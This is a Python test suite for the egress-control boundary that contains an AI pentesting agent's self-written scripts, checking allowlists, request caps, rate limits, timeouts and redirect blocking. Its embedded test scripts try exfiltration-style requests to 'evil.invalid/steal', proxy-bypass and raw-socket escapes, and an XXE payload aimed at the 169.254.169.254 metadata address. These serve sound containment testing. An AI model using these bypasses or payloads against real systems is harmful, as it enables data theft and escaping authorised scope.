"""
tests/test_egress_boundary.py

Safety proofs for the single mediated egress boundary (core/egress_proxy.py,
core/tools/script_runner.py, ll-finetuning/rag/core/command_executor.py).

Tests prove:
  1. Model-authored script connecting to a NON-allowlisted host is BLOCKED
     regardless of technique (standard HTTP, proxies={} bypass, raw socket).
  2. Single subprocess issuing N > max_requests real HTTP requests is aborted
     at the cap (real per-HTTP-request counting, not subprocess counting).
  3. Global rate limit is enforced and aborts the action.
  4. Per-request timeout is enforced (and self_script respects egress timeout).
  5. Payload CONTAINING a foreign URL (e.g. 169.254.169.254) POSTed to the
     allowlisted target is ALLOWED (destination, not content).
  6. Redirect (302 Location) to a non-allowlisted host is BLOCKED.
  7. Collaborator host env allowlist + real-vs-lab limit tightness.
"""

import http.server
import json
import os
import socketserver
import sys
import threading
import time
from typing import List, Tuple

import pytest

from core.action_contract import ActionRegistry, AIActionProposal
from core.command_executor import CommandExecutor
from core.egress_proxy import EgressPolicy, EgressProxy
from core.scope import Scope
from agents.common.self_scripting import SELF_SCRIPT, build_self_script


class _QuietHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return


class _LocalTestServer:
    """Ephemeral local HTTP server for real end-to-end egress tests."""

    def __init__(self):
        self.received_posts: List[bytes] = []
        self.request_count: int = 0
        self.sleep_seconds: float = 0.0
        self.redirect_to: str = ""
        srv_self = self

        class _H(_QuietHandler):
            def do_GET(self):
                srv_self.request_count += 1
                if srv_self.sleep_seconds > 0:
                    time.sleep(srv_self.sleep_seconds)
                if srv_self.redirect_to:
                    self.send_response(302)
                    self.send_header("Location", srv_self.redirect_to)
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                body = b"ALLOWLISTED_OK"
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_POST(self):
                srv_self.request_count += 1
                n = int(self.headers.get("Content-Length", "0") or "0")
                data = self.rfile.read(n) if n > 0 else b""
                srv_self.received_posts.append(data)
                body = b"POST_ACCEPTED:" + data
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        class _TS(socketserver.ThreadingMixIn, http.server.HTTPServer):
            daemon_threads = True

        self._srv = _TS(("127.0.0.1", 0), _H)
        self.port = self._srv.server_address[1]
        self._thread = threading.Thread(target=self._srv.serve_forever, daemon=True)

    def __enter__(self):
        self._thread.start()
        return self

    def __exit__(self, *args):
        self._srv.shutdown()
        self._srv.server_close()
        self._thread.join(timeout=2.0)


def _run_self_script(
    monkeypatch,
    code: str,
    target_url: str,
    executor: CommandExecutor = None,
    in_scope: List[str] = None,
) -> dict:
    # E1: 'lab' is established by the TRUSTED scope signal, not an env var. The
    # dangerous opt-in flag is then honored (self_script is Tier 2) so the action
    # auto-runs and the egress proxy actually executes.
    monkeypatch.setenv("PENTEST_LAB_AUTO_APPROVE_DANGEROUS", "1")
    scope = Scope(
        target=target_url,
        in_scope=in_scope or [target_url],
        active_testing_allowed=True,
        active_network_allowed=True,
        state_changes_allowed=True,
        single_host_only=True,
        engagement_kind="lab",
    )
    registry = ActionRegistry(agent_name="test")
    registry.register(SELF_SCRIPT, build_self_script)
    exec_inst = executor or CommandExecutor(read_only=False)
    proposal = AIActionProposal(
        decision="propose_action",
        action_id="self_script",
        target=target_url,
        parameters={
            "target": target_url,
            "hypothesis": "egress test",
            "code": code,
        },
        rationale="egress boundary verification",
    )
    return exec_inst.execute_action(proposal, registry, scope, [], mode="automated")


def test_non_allowlisted_host_blocked_all_methods(monkeypatch):
    """A model-authored script trying to hit a non-allowlisted host is BLOCKED
    whether it uses urllib/proxy, requests(proxies={}), or raw socket."""
    with _LocalTestServer() as allowed_srv, _LocalTestServer() as forbidden_srv:
        # Allowed is localhost:<allowed_srv.port>; forbidden is evil.example (and
        # also test a different port / non-allowlisted host)
        target = f"http://127.0.0.1:{allowed_srv.port}"
        code = f"""
import urllib.request, socket, json
blocked = []
# 1. Standard urllib (routes through HTTP_PROXY -> proxy 403)
try:
    urllib.request.urlopen("http://evil.invalid/steal", timeout=3)
    blocked.append("ERR_URLLIB_SUCCEEDED")
except Exception as e:
    blocked.append("urllib:" + type(e).__name__ + ":" + str(e))

# 2. Proxy-bypass attempt via ProxyHandler({{}}) -> blocked by socket guard
try:
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({{}}))
    opener.open("http://127.0.0.1:{forbidden_srv.port}/steal", timeout=3)
    blocked.append("ERR_BYPASS_SUCCEEDED")
except Exception as e:
    blocked.append("bypass:" + type(e).__name__ + ":" + str(e))

# 3. Raw socket attempt -> blocked by socket guard
try:
    s = socket.create_connection(("127.0.0.1", {forbidden_srv.port}), timeout=3)
    s.close()
    blocked.append("ERR_SOCKET_SUCCEEDED")
except Exception as e:
    blocked.append("socket:" + type(e).__name__ + ":" + str(e))

print(json.dumps({{"vuln_signal": {{"confirmed": False, "vuln_class": "self_script", "summary": " | ".join(blocked)}}}}))
"""
        res = _run_self_script(monkeypatch, code, target)
        assert res["status"] == "success"
        stdout = res["results"][0]["stdout"]
        assert "ERR_URLLIB_SUCCEEDED" not in stdout
        assert "ERR_BYPASS_SUCCEEDED" not in stdout
        assert "ERR_SOCKET_SUCCEEDED" not in stdout
        assert forbidden_srv.request_count == 0
        assert any(ev["category"] == "scope_escape_blocked" for ev in res["egress_stats"]["blocked_events"])


def test_single_subprocess_many_requests_aborted_at_cap(monkeypatch):
    """A single self_script subprocess issuing N > max_requests real HTTP
    requests is aborted at the cap, and global_request_count reflects real
    HTTP requests (not 1 subprocess)."""
    monkeypatch.setenv("PENTEST_LAB_MAX_REQUESTS_PER_ACTION", "4")
    monkeypatch.setenv("PENTEST_LAB_GLOBAL_REQUEST_CAP", "100")
    with _LocalTestServer() as srv:
        target = f"http://127.0.0.1:{srv.port}"
        code = f"""
import urllib.request, json
statuses = []
for i in range(8):
    try:
        with urllib.request.urlopen("{target}/item?id=" + str(i), timeout=3) as r:
            statuses.append(r.status)
    except urllib.error.HTTPError as e:
        statuses.append(e.code)
print(json.dumps({{"statuses": statuses}}))
"""
        executor = CommandExecutor(read_only=False)
        res = _run_self_script(monkeypatch, code, target, executor=executor)
        assert res["status"] == "rejected"
        assert res["rejection_category"] == "blast_radius_exceeded"
        assert "max_requests_per_action=4" in res["rejection_reason"]
        assert res["egress_stats"]["action_request_count"] == 4
        assert executor._global_request_count == 4
        assert srv.request_count == 4


def test_global_rate_limit_enforced(monkeypatch):
    """Exceeding rate_limit_rps refuses further requests and aborts action."""
    monkeypatch.setenv("PENTEST_LAB_RATE_LIMIT_RPS", "3")
    monkeypatch.setenv("PENTEST_LAB_MAX_REQUESTS_PER_ACTION", "50")
    with _LocalTestServer() as srv:
        target = f"http://127.0.0.1:{srv.port}"
        code = f"""
import urllib.request, json
for i in range(6):
    try:
        urllib.request.urlopen("{target}/ping/" + str(i), timeout=3).read()
    except Exception:
        pass
"""
        res = _run_self_script(monkeypatch, code, target)
        assert res["status"] == "rejected"
        assert res["rejection_category"] == "rate_limit_exceeded"
        assert "rate limit exceeded" in res["rejection_reason"].lower()
        assert srv.request_count == 3


def test_per_request_timeout_enforced_and_aligned(monkeypatch):
    """Per-request timeout is enforced by proxy (504) AND build_self_script
    uses PENTEST_EGRESS_TIMEOUT rather than undercutting it with --timeout 20."""
    monkeypatch.setenv("PENTEST_LAB_MAX_REQUEST_TIMEOUT", "1")
    with _LocalTestServer() as srv:
        srv.sleep_seconds = 3.0
        target = f"http://127.0.0.1:{srv.port}"
        code = f"""
import urllib.request, urllib.error, json
code_got = None
try:
    urllib.request.urlopen("{target}/slow", timeout=10)
except urllib.error.HTTPError as e:
    code_got = e.code
print(json.dumps({{"vuln_signal": {{"confirmed": False, "vuln_class": "self_script", "summary": f"http={{code_got}}"}}}}))
"""
        res = _run_self_script(monkeypatch, code, target)
        assert res["status"] == "success"
        assert "http=504" in res["results"][0]["stdout"]

    # Also verify build_self_script does not undercut PENTEST_EGRESS_TIMEOUT=45 with 20
    monkeypatch.setenv("PENTEST_EGRESS_TIMEOUT", "45")
    from agents.common.self_scripting import SelfScriptParams
    argv = build_self_script(SelfScriptParams(target="http://example.com", hypothesis="t", code="print(1)"))
    assert argv[0][argv[0].index("--timeout") + 1] == "45"


def test_payload_with_foreign_url_posted_to_allowlisted_target_is_allowed(monkeypatch):
    """Destination, NOT content: an XXE/SSRF payload containing http://169.254.169.254/
    POSTed to the allowlisted target MUST be allowed through."""
    with _LocalTestServer() as srv:
        target = f"http://127.0.0.1:{srv.port}"
        code = f"""
import urllib.request, json
payload = b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&e;</r>'
req = urllib.request.Request("{target}/stock", data=payload, method="POST", headers={{"Content-Type": "application/xml"}})
with urllib.request.urlopen(req, timeout=3) as r:
    body = r.read().decode("utf-8")
print(json.dumps({{"vuln_signal": {{"confirmed": False, "vuln_class": "xxe", "summary": body}}}}))
"""
        res = _run_self_script(monkeypatch, code, target)
        assert res["status"] == "success"
        assert "169.254.169.254" in res["results"][0]["stdout"]
        assert len(srv.received_posts) == 1
        assert b"169.254.169.254" in srv.received_posts[0]


def test_redirect_to_non_allowlisted_host_blocked(monkeypatch):
    """A 302 Location redirect to a non-allowlisted host is blocked (403) by
    the proxy so redirect-following clients cannot escape scope."""
    with _LocalTestServer() as srv, _LocalTestServer() as foreign_srv:
        srv.redirect_to = "http://evil.invalid/steal-token"
        target = f"http://127.0.0.1:{srv.port}"
        code = f"""
import urllib.request, urllib.error, json
err_code = None
try:
    urllib.request.urlopen("{target}/redir", timeout=3)
except urllib.error.HTTPError as e:
    err_code = e.code
print(json.dumps({{"vuln_signal": {{"confirmed": False, "vuln_class": "self_script", "summary": f"redir_status={{err_code}}"}}}}))
"""
        res = _run_self_script(monkeypatch, code, target)
        assert res["status"] == "success"
        assert "redir_status=403" in res["results"][0]["stdout"]
        assert foreign_srv.request_count == 0
        assert any(ev["category"] == "redirect_out_of_scope" for ev in res["egress_stats"]["blocked_events"])


def test_collaborator_allowlist_and_real_tighter_than_lab(monkeypatch):
    monkeypatch.setenv("PENTEST_COLLABORATOR_HOST", "oob.example.net")
    scope = Scope(target="https://target.example.com", single_host_only=True)
    lab_pol = EgressPolicy.from_scope(scope, target_kind="lab")
    real_pol = EgressPolicy.from_scope(scope, target_kind="real")
    assert lab_pol.is_host_allowed("target.example.com")[0] is True
    assert lab_pol.is_host_allowed("oob.example.net")[0] is True
    assert lab_pol.is_host_allowed("sub.target.example.com")[0] is False  # single_host_only
    assert lab_pol.is_host_allowed("evil.com")[0] is False
    assert real_pol.rate_limit_rps < lab_pol.rate_limit_rps
    assert real_pol.max_requests_per_action < lab_pol.max_requests_per_action
    assert real_pol.request_timeout < lab_pol.request_timeout
